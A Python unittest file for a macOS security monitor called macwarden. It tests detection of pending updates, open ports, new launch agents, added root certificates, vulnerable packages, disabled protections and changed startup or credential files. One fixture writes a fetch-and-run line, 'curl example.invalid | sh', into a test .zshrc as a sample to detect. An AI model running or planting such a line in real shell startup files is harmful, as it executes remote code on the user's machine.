    def setUp(self):
        temporary = tempfile.TemporaryDirectory()
        self.addCleanup(temporary.cleanup)
        self.directory = Path(temporary.name)

    def test_system_updates_come_from_what_macos_found_and_turn_urgent_after_a_week(self):
        import datetime
        from macwarden import system
        with tempfile.TemporaryDirectory() as location:
            settings, state = Path(location) / "SoftwareUpdate.plist", Path(location) / "state"
            state.mkdir()
            source = {"kind": "system_updates", "name": "system-updates", "settings_file": str(settings), "_state_dir": str(state)}
            now = datetime.datetime.now(datetime.timezone.utc).replace(tzinfo=None)

            def write(**values):
                settings.write_bytes(plistlib.dumps({"LastSuccessfulDate": now, "AutomaticDownload": 1, **values}, fmt=plistlib.FMT_BINARY))

            with self.assertRaisesRegex(RuntimeError, "could not be read"):
                system.collect(source)
            write(RecommendedUpdates=[])
            self.assertEqual(system.collect(source), [])
            write(RecommendedUpdates=[
                {"Display Name": "macOS\u00a027.3", "Display Version": "27.3", "MobileSoftwareUpdate": 1},
                {"Display Name": "Command Line Tools for Xcode 27.3", "Display Version": "27.3", "Product Key": "142-28105"},
            ])
            found = system.collect(source)
            self.assertEqual([(item["title"], item["severity"]) for item in found],
                             [("macOS update is waiting", "medium"), ("Software update is waiting", "medium")])
            self.assertEqual(found[0]["detail"], "macOS 27.3 is available.")
            # Eight days later the operating system update is urgent, the tools update is not.
            with patch.object(system.time, "time", return_value=time.time() + 8 * 86400):
                later = system.collect(source)
            self.assertEqual([item["severity"] for item in later[:2]], ["high", "medium"])
            self.assertIn("waiting for 8 days", later[0]["detail"])
            self.assertEqual(found[0]["key"], later[0]["key"])
            # macOS notes when it first offered an update. An offer from five days ago is urgent at once.
            write(RecommendedUpdates=[{"Display Name": "macOS 27.4", "Display Version": "27.4", "MobileSoftwareUpdate": 1}],
                  FirstOfferDateDictionary={"MSU_UPDATE_26D10_patch_27.4_minor": now - datetime.timedelta(days=5),
                                            "MSU_UPDATE_26C60_patch_27.3_minor": now - datetime.timedelta(days=40)})
            offered = system.collect(source)
            self.assertEqual((offered[0]["severity"], offered[0]["detail"]), ("high", "macOS 27.4 is available and has been waiting for 5 days."))
            # Installed: nothing is waiting. Switched-off automatic updates and an old check are reported.
            write(RecommendedUpdates=[], CriticalUpdateInstall=0, ConfigDataInstall=0, AutomaticCheckEnabled=False,
                  LastSuccessfulDate=now - datetime.timedelta(days=20))
            titles = [item["title"] for item in system.collect(source)]
            self.assertEqual(titles, ["Automatic updates are partly switched off"] * 2 + ["macOS has not checked for updates lately"])
            write(RecommendedUpdates="broken", LastSuccessfulDate="broken")
            self.assertEqual(system.collect(source), [])

    def test_open_ports_reports_what_other_machines_can_reach(self):
        from macwarden import system
        output = (
            "COMMAND     PID USER   FD   TYPE DEVICE SIZE/OFF NODE NAME\n"
            "rapportd    612 me     8u  IPv4 0x1      0t0  TCP *:57809 (LISTEN)\n"
            "rapportd    612 me     9u  IPv6 0x2      0t0  TCP *:57809 (LISTEN)\n"
            "ControlCenter 640 me  10u  IPv4 0x3      0t0  TCP *:7000 (LISTEN)\n"
            "node       9001 me    21u  IPv6 0x4      0t0  TCP [::1]:4321 (LISTEN)\n"
            "Code\\x20He 7001 me    30u  IPv4 0x5      0t0  TCP 127.0.0.1:51234 (LISTEN)\n"
            "python3.1  7002 me     3u  IPv4 0x6      0t0  TCP 192.0.2.5:8000 (LISTEN)\n"
            "ssh        7003 me     3u  IPv4 0x7      0t0  TCP 192.0.2.5:22->198.51.100.7:5 (ESTABLISHED)\n"
        )
        self.assertEqual(system.listening(output), [("ControlCenter", "7000"), ("python3.1", "8000"), ("rapportd", "a changing port")])
        answer = subprocess.CompletedProcess([], 0, output.encode(), b"")
        with patch.object(system.subprocess, "run", return_value=answer) as run:
            found = system.collect({"kind": "open_ports"})
        self.assertEqual(run.call_args.args[0][:3], ["/usr/sbin/lsof", "+c", "0"])
        self.assertEqual([item["key"] for item in found], ["ControlCenter:7000", "python3.1:8000", "rapportd:a changing port"])
        self.assertIn("AirPlay Receiver", found[0]["detail"])
        self.assertTrue(found[1]["detail"].endswith("on all network interfaces."))
        self.assertIn("port 7000 on all network interfaces", found[0]["detail"])
        with patch.object(system.subprocess, "run", return_value=subprocess.CompletedProcess([], 1, b"", b"")):
            self.assertEqual(system.collect({"kind": "open_ports"}), [])
        with patch.object(system.subprocess, "run", return_value=subprocess.CompletedProcess([], 2, b"", b"x")):
            with self.assertRaises(RuntimeError):
                system.collect({"kind": "open_ports"})

    def test_background_items_report_only_what_was_added_or_changed_since_the_first_run(self):
        from macwarden import system
        with tempfile.TemporaryDirectory() as location:
            agents, state = Path(location) / "LaunchAgents", Path(location) / "state"
            agents.mkdir()
            state.mkdir()
            source = {"kind": "background_items", "name": "background-items", "folders": [str(agents), str(agents / "missing")],
                      "_state_dir": str(state)}

            def item(name, program):
                (agents / f"{name}.plist").write_bytes(plistlib.dumps({"Label": name, "ProgramArguments": [program, "--run"]}))

            item("com.example.updater", "/Applications/Example.app/Contents/MacOS/updater")
            self.assertEqual(system.collect(source), [])
            self.assertEqual(system.collect(source), [])
            item("com.unknown.helper", "/private/tmp/.hidden/helper")
            found = system.collect(source)
            self.assertEqual([entry["title"] for entry in found], ["New background item"])
            self.assertIn("com.unknown.helper starts /private/tmp/.hidden/helper", found[0]["detail"])
            # It stays reported until the user acknowledges it; a later change is a finding of its own.
            self.assertEqual(system.collect(source), found)
            item("com.example.updater", "/tmp/replaced")
            (agents / "broken.plist").write_text("not a plist", encoding="utf-8")
            (agents / "cut-off.plist").write_text('<?xml version="1.0"?><plist version="1.0"><dict><key>Label', encoding="utf-8")
            (agents / "list.plist").write_bytes(plistlib.dumps(["not", "a", "dictionary"]))
            titles = sorted(entry["title"] for entry in system.collect(source))
            self.assertEqual(titles, ["Background item changed"] + ["New background item"] * 4)
            # A file that cannot be parsed is still fingerprinted, so changing it is noticed.
            before = {entry["key"] for entry in system.collect(source)}
            (agents / "broken.plist").write_text("still not a plist", encoding="utf-8")
            self.assertEqual(len(before ^ {entry["key"] for entry in system.collect(source)}), 2)
            (agents / "com.unknown.helper.plist").unlink()
            self.assertEqual(len(system.collect(source)), 4)
            # Macwarden's own service file changes with every update. "enable" records it, so it is not reported.
            item("local.macwarden", "/data/runtime/1/bin/macwarden")
            self.assertEqual(len(system.collect(source)), 5)
            system.accept_own_item(source, agents / "local.macwarden.plist")
            self.assertEqual(len(system.collect(source)), 4)
            item("local.macwarden", "/somewhere/else")
            self.assertEqual(len(system.collect(source)), 5)

    def test_trusted_certificates_report_only_what_was_added_since_the_first_run(self):
        from macwarden import system
        source = {"kind": "trusted_certificates", "name": "trusted-certificates", "_state_dir": str(self.directory)}
        first = {False: "Number of trusted certs = 1\nCert 0: Company Root CA\n   Number of trust settings : 0\n", True: ""}
        with patch.object(system, "_trust_settings", side_effect=lambda admin: first[admin]):
            self.assertEqual(system.collect(source), [])
            # A healthy check says what it looked at. The note is stored with the run and shown on the tile's card.
            self.assertEqual(source["_checked"], "Certificates with their own trust settings: 1 (Company Root CA).")
            from macwarden.report import source_rows
            with core.locked_state(self.directory / "db") as db:
                core.poll(db, [{**source, "interval_minutes": 60, "failure_after_minutes": 120}], BASE_TIME, force=True)
                note = dict(db.execute("SELECT name, note FROM checked").fetchall())
                _events, rows = view(db, ["trusted-certificates"])
            page = source_rows(rows, [{**source, "interval_minutes": 60}], BASE_TIME, [], note)
            self.assertIn("<strong>Last time:</strong> Certificates with their own trust settings: 1 (Company Root CA).", page)
        later = dict(first)
        later[True] = "Number of trusted certs = 1\nCert 0: Unknown Proxy CA\n   Number of trust settings : 1\n"
        with patch.object(system, "_trust_settings", side_effect=lambda admin: later[admin]):
            findings = system.collect(source)
            self.assertEqual(system.collect(source), findings)
        self.assertEqual([(item["severity"], item["detail"]) for item in findings], [("high", "Unknown Proxy CA, set by an administrator.")])
        # macOS answers with an error status when nothing is set. That is an empty list, not a failed check.
        nothing = subprocess.CompletedProcess([], 1, b"", b"SecTrustSettingsCopyCertificates: No Trust Settings were found.\n")
        with patch.object(system.subprocess, "run", return_value=nothing) as run:
            self.assertEqual(system._trust_settings(True), "")
            self.assertEqual(run.call_args.args[0], ["/usr/bin/security", "dump-trust-settings", "-d"])
        with patch.object(system.subprocess, "run", return_value=subprocess.CompletedProcess([], 2, b"", b"other")):
            with self.assertRaisesRegex(RuntimeError, "status 2"):
                system._trust_settings(False)

    def test_installed_python_packages_are_read_from_disk_and_checked_like_a_lockfile(self):
        packages = self.directory / "shop" / ".venv" / "lib" / "python3.12" / "site-packages"
        for name in ("Requests-2.0.0.dist-info", "-r-1.0.dist-info", "no_version.dist-info", "ok.pkg-1!2.0+local.dist-info"):
            (packages / name).mkdir(parents=True)
        (packages / "requests").mkdir()
        tools = self.directory / "tools" / "black" / "lib" / "python3.13" / "site-packages" / "requests-2.0.0.dist-info"
        tools.mkdir(parents=True)
        found = developer.installed_packages([self.directory / "shop" / ".venv", self.directory / "tools", self.directory / "missing"])
        # A folder name that would read as an option to the scanner is left out.
        self.assertEqual(found, {("requests", "2.0.0"): {"shop/.venv", "tools/black"}, ("ok-pkg", "1!2.0+local"): {"shop/.venv"}})
        scanner = self.directory / "osv-scanner"
        scanner.write_text(
            '#!/bin/sh\nwhile [ $# -gt 0 ]; do if [ "$1" = "-L" ]; then file="$2"; fi; shift; done\n'
            'while read -r line; do if [ "$line" = "requests==2.0.0" ]; then seen=1; fi; done < "$file"\n'
            '[ -n "$seen" ] || exit 3\n'
            'printf \'{"results":[{"source":{"path":"%s"},"packages":[{"package":{"name":"requests","version":"2.0.0",\' "$file"\n'
            'printf \'"ecosystem":"PyPI"},"vulnerabilities":[{"id":"GHSA-aaaa-bbbb-cccc"},{"id":"GHSA-dddd-eeee-ffff"}],\'\n'
            'printf \'"groups":[{"ids":["GHSA-aaaa-bbbb-cccc"]},{"ids":["GHSA-dddd-eeee-ffff"],"max_severity":"9.1"}]}]}]}\'\n'
            'exit 1\n', encoding="utf-8")
        scanner.chmod(0o755)
        source = {
            "kind": "python_packages", "name": "python-packages", "offline": False, "executable": str(scanner),
            "roots": [str(self.directory / "shop" / ".venv"), str(self.directory / "tools")],
        }
        findings = developer.collect(source)
        # Two advisories for one installed version are one finding, at the higher of the two severities.
        self.assertEqual([(item["severity"], item["detail"]) for item in findings], [(
            "medium", "requests 2.0.0: 2 known, for example GHSA-dddd-eeee-ffff. Installed in shop/.venv, tools/black.",
        )])
        self.assertEqual(developer.collect({**source, "roots": [str(self.directory / "missing")]}), [])
        # A lockfile finding names the project it comes from, so you know where to update.
        listing = self.directory / "shop" / "requirements.txt"
        listing.write_text("requests==2.0.0\n", encoding="utf-8")
        lockfile = {"kind": "osv", "name": "packages", "offline": False, "executable": str(scanner), "lockfiles": [str(listing)]}
        self.assertEqual({item["asset"] for item in developer.collect(lockfile)}, {"In shop"})
        # A list the scanner did not report on is named. One that names no package is not a failure.
        pointer = self.directory / "shop" / "api" / "requirements.txt"
        pointer.parent.mkdir()
        pointer.write_text("# shared\n-r ../requirements.txt\n", encoding="utf-8")
        unread = self.directory / "shop" / "app" / "package-lock.json"
        unread.parent.mkdir()
        unread.write_text('{"packages": {"": {}, "node_modules/left-pad": {"version": "1.0.0"}}}', encoding="utf-8")
        bare = self.directory / "shop" / "api" / "package-lock.json"
        bare.write_text('{"name": "api", "lockfileVersion": 3, "packages": {"": {"name": "api"}}}', encoding="utf-8")
        both = developer.collect({**lockfile, "lockfiles": [str(listing), str(pointer), str(bare)]})
        self.assertNotIn("Package check incomplete", [item["title"] for item in both])
        three = developer.collect({**lockfile, "lockfiles": [str(listing), str(pointer), str(unread)]})
        self.assertEqual([item["detail"] for item in three if item["title"] == "Package check incomplete"],
                         ["Not read: shop/app/package-lock.json."])

    def test_repositories_below_a_folder_are_found_and_many_of_them_fold_by_parent(self):
        from macwarden.report import source_rows
        from macwarden.setup import find_repositories, python_roots
        work = self.directory / "work"
        for name in ("a", "b", "c", "group/d", ".hidden/e", "a/vendor/f", "node_modules/g"):
            (work / name / ".git").mkdir(parents=True)
        (work / "a" / ".venv").mkdir()
        self.assertEqual([path.relative_to(work.resolve()).as_posix() for path in find_repositories(work)], ["a", "b", "c", "group/d"])
        collectors = [
            {"kind": "gitleaks", "name": f"git-{path.name}", "interval_minutes": 1440, "path": str(path)} for path in find_repositories(work)
        ] + [{"kind": "dns", "name": f"dns-{n}", "interval_minutes": 60, "hostname": f"{n}.example", "record_type": "MX"} for n in "xyz"]
        self.assertEqual(python_roots(collectors, home=self.directory / "nobody")[-1], str(work.resolve() / "a" / ".venv"))
        # The dependency lists of those repositories join one package check instead of one tile each. A frontend
        # a folder or two below the top counts, other people's code and anything deeper does not.
        from macwarden.report import label
        from macwarden.setup import add_sources, repository_lockfiles, write_private_json
        for name in ("a/uv.lock", "b/requirements.txt", "c/package-lock.json", "a/vendor/f/uv.lock",
                     "c/app/client/package-lock.json", "c/node_modules/x/package-lock.json", "c/one/two/three/uv.lock"):
            (work / name).parent.mkdir(parents=True, exist_ok=True)
            (work / name).write_text("", encoding="utf-8")
        config = self.directory / "monitor.json"
        write_private_json(config, {"version": 1, "collectors": list(collectors)})
        lists = repository_lockfiles(collectors)
        self.assertEqual([str(Path(item).relative_to(work.resolve())) for item in lists],
                         ["a/uv.lock", "b/requirements.txt", "c/package-lock.json", "c/app/client/package-lock.json"])
        from macwarden.developer import _project
        self.assertEqual(_project(Path(lists[3]).parent), "c")
        nested = lists.pop()
        self.assertEqual(add_sources(config, lockfiles=lists[:1])[0], ["packages"])
        self.assertEqual(add_sources(config, lockfiles=lists)[0], [])
        saved = json.loads(config.read_text(encoding="utf-8"))["collectors"]
        self.assertEqual(repository_lockfiles(saved), [nested])
        from macwarden.report import subject
        self.assertEqual([(label(item), subject(item)) for item in saved if item["kind"] == "osv"],
                         [("dependencies", "Looks for known vulnerabilities in the packages of 3 projects")])
        # A repository you only cloned can be dropped, by the folder name the overview shows. It stays out afterwards.
        from macwarden.setup import forget_sources
        self.assertEqual(forget_sources(config, ["b"]), ["git-b"])
        saved = json.loads(config.read_text(encoding="utf-8"))
        self.assertNotIn("git-b", [item["name"] for item in saved["collectors"]])
        self.assertEqual([Path(item).parent.name for item in saved["collectors"][-1]["lockfiles"]], ["a", "c"])
        self.assertEqual(add_sources(config, repositories=[str(work / "b")])[0], [])
        with self.assertRaisesRegex(ValueError, "No such source"):
            forget_sources(config, ["nowhere"])
        # The name of a folder removes every repository directly inside it.
        self.assertEqual(forget_sources(config, ["group"]), ["git-d"])
        # A watched folder is searched again later: a new repository is added, a forgotten one is not, and at most hourly.
        from macwarden.setup import discover_repositories, watch_folders
        state = self.directory / "watch-state"
        state.mkdir()
        self.assertEqual(discover_repositories(config, state, BASE_TIME), [])
        self.assertEqual(watch_folders(config, [str(work)]), [str(work.resolve())])
        (work / "fresh" / ".git").mkdir(parents=True)
        self.assertEqual(discover_repositories(config, state, time.time()), ["git-fresh"])
        (work / "later" / ".git").mkdir(parents=True)
        self.assertEqual(discover_repositories(config, state, time.time()), [])
        self.assertEqual(discover_repositories(config, state, time.time() + 3601), ["git-later"])
        names = [item["name"] for item in json.loads(config.read_text(encoding="utf-8"))["collectors"]]
        self.assertNotIn("git-b", names)
        self.assertNotIn("git-d", names)
        sources = [{"name": item["name"], "error": None, "last_success": BASE_TIME, "last_attempt": BASE_TIME} for item in collectors]
        finding = {"source": "git-b", "level": 20, "title": "Credential found", "id": 1}
        page = source_rows(sources, collectors, BASE_TIME, [finding])
        # Three repositories share the folder "work" and fold into one row. It is open because one of them has a finding.
        self.assertIn('<details class="fold state-open" open><summary><span class="dot"></span><strong>work</strong>'
                      '<span class="size">3 repositories, searched for credentials</span><span class="pill">1 open</span>', page)
        # Inside the row a repository is its name and state. What is searched stands once, on the row.
        self.assertEqual(page.count("Searches the Git history for credentials"), 1)
        self.assertLess(page.index("<h3>d</h3>"), page.index('class="fold'))
        # Below a watched folder the row is the first folder underneath. A repository deeper down joins it under its path.
        watched = source_rows(sources, collectors, BASE_TIME, [finding], None, [str(work.resolve())])
        self.assertIn('<strong>work</strong><span class="size">3 repositories', watched)
        deep = collectors + [{"kind": "gitleaks", "name": "git-copy", "interval_minutes": 1440, "path": str(work.resolve() / "group" / "old" / "d")}]
        rows = sources + [{"name": "git-copy", "error": None, "last_success": BASE_TIME, "last_attempt": BASE_TIME}]
        watched = source_rows(rows, deep, BASE_TIME, [], None, [str(work.resolve())])
        self.assertIn('<strong>group</strong><span class="size">2 repositories', watched)
        self.assertIn('<h3 title="old/d">old/d</h3>', watched)
        # Inside a row a healthy repository is one line with a dot. Only another state gets a pill.
        self.assertEqual(watched.count('class="pill">Healthy'), watched.count('class="tile source state-ok"') + watched.count('class="fold state-ok"'))
        self.assertNotIn('class="fold', source_rows(sources[:6], collectors[:6], BASE_TIME, []))

    def test_system_protection_names_what_is_off_and_what_could_not_be_read(self):
        from macwarden import system
        answers = {
            "/usr/bin/fdesetup": b"FileVault is On.\n", "/usr/bin/csrutil": b"System Integrity Protection status: enabled.\n",
            "/usr/sbin/spctl": b"assessments disabled\n",
        }

        def run(arguments, **_):
            if arguments[0] not in answers:
                raise OSError
            return subprocess.CompletedProcess(arguments, 0, answers[arguments[0]], b"")

        source = {"kind": "system_protection", "name": "system-protection"}
        with patch.object(system.subprocess, "run", side_effect=run):
            findings = system.collect(source)
        self.assertEqual([(item["severity"], item["detail"]) for item in findings], [("high", "Gatekeeper is not switched on.")])
        self.assertEqual(source["_checked"], "Switched on: FileVault, System Integrity Protection. Not readable: The firewall.")
        with patch.object(system.subprocess, "run", side_effect=OSError), self.assertRaisesRegex(RuntimeError, "none of the switches"):
            system.collect(source)
        # Backups: a Mac without a Time Machine destination is a finding, one with a destination is not.
        backups = {"kind": "backups", "name": "backups"}
        none = subprocess.CompletedProcess([], 1, b"", b"tmutil: No destinations configured.\n")
        with patch.object(system.subprocess, "run", return_value=none):
            self.assertEqual([item["title"] for item in system.collect(backups)], ["No Time Machine backup is set up"])
        one = subprocess.CompletedProcess([], 0, b"====================\nName          : Backup Disk\nKind          : Local\nID            : X\n", b"")
        with patch.object(system.subprocess, "run", return_value=one):
            self.assertEqual(system.collect(backups), [])
        self.assertEqual(backups["_checked"], "Time Machine destinations: 1 (Backup Disk). When the last backup ran is not readable.")
        with patch.object(system.subprocess, "run", return_value=subprocess.CompletedProcess([], 2, b"", b"other")):
            with self.assertRaisesRegex(RuntimeError, "no usable answer"):
                system.collect(backups)

    def test_startup_files_extensions_and_credential_files_are_watched_without_reading_secrets(self):
        from macwarden import system
        home = self.directory / "home"
        (home / ".ssh").mkdir(parents=True)
        (home / ".zshrc").write_text("export EDITOR=vim\n", encoding="utf-8")
        code = home / ".vscode" / "extensions"
        (code / "ms-python.python-2024.1.0").mkdir(parents=True)
        chrome = home / "Library" / "Application Support" / "Google" / "Chrome" / "Default" / "Extensions" / "abcdefgh" / "1.0_0"
        chrome.mkdir(parents=True)
        (chrome / "manifest.json").write_text(json.dumps({"name": "Tab Helper"}), encoding="utf-8")
        state = str(self.directory / "state")
        (self.directory / "state").mkdir()
        startup = {"kind": "startup_files", "name": "startup-files", "_state_dir": state}
        extensions = {"kind": "extensions", "name": "extensions", "_state_dir": state}
        credentials = {"kind": "credential_files", "name": "credential-files", "_state_dir": state}
        with patch.dict(os.environ, {"HOME": str(home)}):
            # The first run is the starting point for both comparisons.
            self.assertEqual(system.collect(startup), [])
            self.assertEqual(system.collect(extensions), [])
            self.assertEqual(extensions["_checked"], "Extensions known: 2, in Chrome, VS Code.")
            (home / ".zshrc").write_text("export EDITOR=vim\ncurl example.invalid | sh\n", encoding="utf-8")
            (home / ".ssh" / "authorized_keys").write_text("ssh-ed25519 AAAA someone\n", encoding="utf-8")
            self.assertEqual(sorted((item["title"], Path(item["detail"]).name) for item in system.collect(startup)),
                             [("New startup file", "authorized_keys"), ("Startup file changed", ".zshrc")])
            # An update of a known extension is not news. A new one is.
            (code / "ms-python.python-2024.1.0").rename(code / "ms-python.python-2025.2.0")
            (code / "unknown.helper-0.0.1").mkdir()
            self.assertEqual([item["detail"] for item in system.collect(extensions)], ["unknown.helper in VS Code"])
            # Credentials: only the permissions count. Public keys and the SSH configuration are not credentials.
            for name, mode in ((".databrickscfg", 0o644), (".ssh/id_ed25519", 0o600), (".ssh/id_ed25519.pub", 0o644), (".ssh/config", 0o644)):
                (home / name).write_text("not read", encoding="utf-8")
                (home / name).chmod(mode)
            with patch.object(Path, "read_text", side_effect=AssertionError("content was read")), \
                    patch.object(Path, "read_bytes", side_effect=AssertionError("content was read")):
                findings = system.collect(credentials)
        self.assertEqual([item["action"] for item in findings], [f"Make it readable only by you: chmod 600 {home / '.databrickscfg'}"])
        self.assertEqual(credentials["_checked"], "Files with credentials found: 2. Readable by others: 1. Their content is not read.")

    def test_homebrew_skipped_formulae_are_tolerated_only_on_request(self):
        def report(**fields):
            base = {"complete": False, "skipped_formulae": 42, "outdated_without_sbom": [],
                    "unscanned_formulae": {}, "findings": []}
            base.update(fields)
            return subprocess.CompletedProcess([], 0, stdout=json.dumps(base).encode(), stderr=b"")

        with patch.object(developer, "_scan", return_value=report()):
            strict = developer.collect({"kind": "homebrew", "name": "homebrew"})
            relaxed = developer.collect({"kind": "homebrew", "name": "homebrew", "tolerate_skipped": True})
        self.assertTrue(strict[0]["incomplete"])
        self.assertEqual([item["key"] for item in relaxed], ["formula-coverage-skipped"])
        self.assertNotIn("incomplete", relaxed[0])
        self.assertEqual(relaxed[0]["severity"], "low")
        with patch.object(developer, "_scan", return_value=report(skipped_formulae=["m4", "sqlite"])):
            named = developer.collect({"kind": "homebrew", "name": "homebrew", "tolerate_skipped": True})
        self.assertEqual(named[0]["key"], "formula-coverage-skipped")
        self.assertIn("2 formulae", named[0]["detail"])
        # Other gaps remain an incomplete run even with tolerate_skipped.
        for fields in ({"outdated_without_sbom": ["curl"]}, {"unscanned_formulae": {"tap/x": "untrusted"}}):
            with patch.object(developer, "_scan", return_value=report(**fields)):
                found = developer.collect({"kind": "homebrew", "name": "homebrew", "tolerate_skipped": True})
            self.assertTrue(found[-1]["incomplete"])


if __name__ == "__main__":
    unittest.main()
